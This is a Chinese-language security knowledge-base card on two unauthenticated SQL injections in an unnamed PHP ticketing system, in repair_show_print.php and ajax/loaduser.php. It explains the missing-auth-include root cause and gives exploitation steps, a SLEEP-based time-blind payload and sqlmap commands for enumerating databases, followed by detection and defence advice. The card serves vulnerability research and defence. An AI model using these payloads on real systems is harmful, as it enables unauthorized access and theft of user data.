---
id: web-generic-sqli-php-unauth-username-concat-repair-print-loaduser
title: 某 PHP 工单系统两处未授权 UserName 拼接 SQL 注入：repair_show_print.php 时间盲注与 ajax/loaduser.php 报错回显
type: scenario
domain: web
path: web/generic/sqli
technique: php-unauth-username-concat-repair-print-loaduser
tags:
- web
- php
- sqli
- unauth
- mysql
- sqlmap
- time-blind
- error-based
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1060
  verified_at: '2026-12-11T02:50:14+08:00'
  notes: 已对照原文与全部17张图片核对；repair_show_print未授权回显与loaduser报错回显、sqlmap时间盲注payload均与截图一致；系统名称版本未披露
url: /docs/web/generic/sqli/web-generic-sqli-php-unauth-username-concat-repair-print-loaduser/
draft: false
kb_aliases:
- repair_show_print.php 注入
- loaduser.php 注入
- UserName 拼接 SQL
- 未授权 SQL 注入
- scan_conn.php 无鉴权
---

## 一句话结论

PHP 工单/客服系统把登录校验放在公共 `conn.php` 里，而 `repair_show_print.php`（未包含该文件）与 `ajax/loaduser.php`（改包含不带校验的 `../inc/scan_conn.php`）都可未登录直接访问，且两者都把 `$_GET["UserName"]` 直接拼进 `where UserName='...'`；未授权即可用 sqlmap 时间盲注拖库，loaduser 还会把完整 SQL 报错回显到页面。

## 原理

- **鉴权在 include 里，漏 include 即未授权**：该系统的受保护页面统一 `require_once("../inc/conn.php")`，由 conn.php 检查 session 并跳转 login.php；`repair_show_print.php` 没有引入该文件，`ajax/loaduser.php` 引入的是 `../inc/scan_conn.php`（仅建连、不含登录校验），于是两个入口在未登录状态可直接访问。
- **参数直拼**：`repair_show_print.php` 取 `$_GET["UserName"]` 后直接构造 `where "UserName='".$UserName."' and operator = '".$manager."' order by ID desc limit 0,1"`；`loaduser.php` 同样取 `$_GET["UserName"]` 拼进 `where "UserName='".$UserName."'"`，后续还用 `$rs["ID"]`、`$rs["area1id"]` 继续拼第二层查询。
- **回显通道**：
  - `repair_show_print.php` 把查询到的用户信息渲染进“工单记录票据”页面，正常/异常响应差异可做布尔判断，sqlmap 以时间盲注确认（`UserName=admin' AND (SELECT ... SLEEP(5)) AND 'x'='x`）。
  - `loaduser.php` 的错误处理把 `MySQL Query Error: SELECT regionname FROM njtregion WHERE id=` 及 Script 路径直接输出，单引号即触发报错回显，属于报错型注入；同样可用时间盲注跑通。
- **为什么成立**：PHP 无统一过滤器时鉴权完全依赖“每个入口记得 include 鉴权文件”，一旦新功能/旧接口遗漏 include，就形成与登录态无关的攻击面；SQL 层又没有参数化，两层缺陷叠加即未授权注入。

## 触发条件

- 目标为该类 PHP 工单/客服系统（部署路径如 `/usr/local/<app>/`，页面为 `repair_show_print.php`、`ajax/loaduser.php` 结构）。
- 两个入口未包含带鉴权的 `conn.php`（或包含的是 `scan_conn.php` 这类无校验连接文件）。
- MySQL 后端；`repair_show_print.php` 的注入位于单引号字符串上下文，`loaduser.php` 的报错直接回显。
- 可外网/内网直接访问上述路径。

## 利用步骤

1. 浏览器直接访问 `repair_show_print.php?UserName=admin`，确认未跳转登录页并回显用户信息（未授权确认）。
2. 单引号探测：`UserName=admin'` 观察页面/报错差异；或直接对 `ajax/loaduser.php?UserName=admin` 访问，页面回显 `MySQL Query Error` 与拼接后的 SQL，确认注入点。
3. 用 sqlmap 对 GET 参数跑时间盲注/报错注入：
   `sqlmap -u "http://target/repair_show_print.php?UserName=admin&ID=1&repairID=1&action=show" -p UserName --batch`
4. 获取库名、表、用户表数据（sqlmap 输出确认 MySQL >= 5.0.12，PHP 5.5.4 环境）。
5. 对 `loaduser.php` 重复同一流程（`-u "http://target/ajax/loaduser.php?UserName=admin" -p UserName`）。

## PoC

```text
# 未授权确认
GET /repair_show_print.php?UserName=admin&ID=1&repairID=1&action=show
-> 直接返回工单记录票据页面，用户账号处回显 admin

GET /ajax/loaduser.php?UserName=admin
-> MySQL Query Error: SELECT regionname FROM njtregion WHERE id= ...
   Script: /ajax/loaduser.php?UserName=admin

# 时间盲注（sqlmap 确认的 payload 形态）
UserName=admin' AND (SELECT 6326 FROM (SELECT(SLEEP(5)))DTwc) AND 'dmZN'='dmZN

# sqlmap
sqlmap -u "http://target/ajax/loaduser.php?UserName=admin" -p UserName --batch --dbs
```

## 变体与关联

- 变体：`repair_show_print.php` 的 `UserName` 同时被未编码输出到页面，同一参数还是反射型 XSS（见关联卡）；`ID`、`repairID` 等参数在同类页面也可能拼接。
- 变体：`scan_conn.php` 换成 `conn_scan.php`、`ajax_conn.php` 等“专用连接文件”，凡是不含登录校验的 include 都是同一审计特征。
- 关联：[[code-analysis-source-audit-php-include-auth-conn-scan-conn]]（按 include 关系找未授权入口的审计方法）、[[web-generic-xss-repair-print-ajax-check-get-param-reflect]]（同系统反射 XSS）。
- 差异：与“登录后注入”不同，本卡两处入口的根因是鉴权 include 缺失，注入本身是常规单引号拼接。

## 检测与防御

- 统一鉴权：所有入口经同一中间件/基类做登录校验，禁止“每个文件自行 include 连接文件”的约定式鉴权；对 ajax/scan 专用入口同样强制校验。
- SQL 全量参数化（PDO 预处理/ORM 绑定），`where` 条件禁止字符串拼接。
- 关闭生产环境 SQL 报错回显，错误统一进日志。
- 检测：未登录请求命中 `repair_show_print.php`/`ajax/loaduser.php` 且带单引号、`SLEEP`、`AND 1=1` 等特征；同一 IP 对 GET 参数的高频时间差分探测。
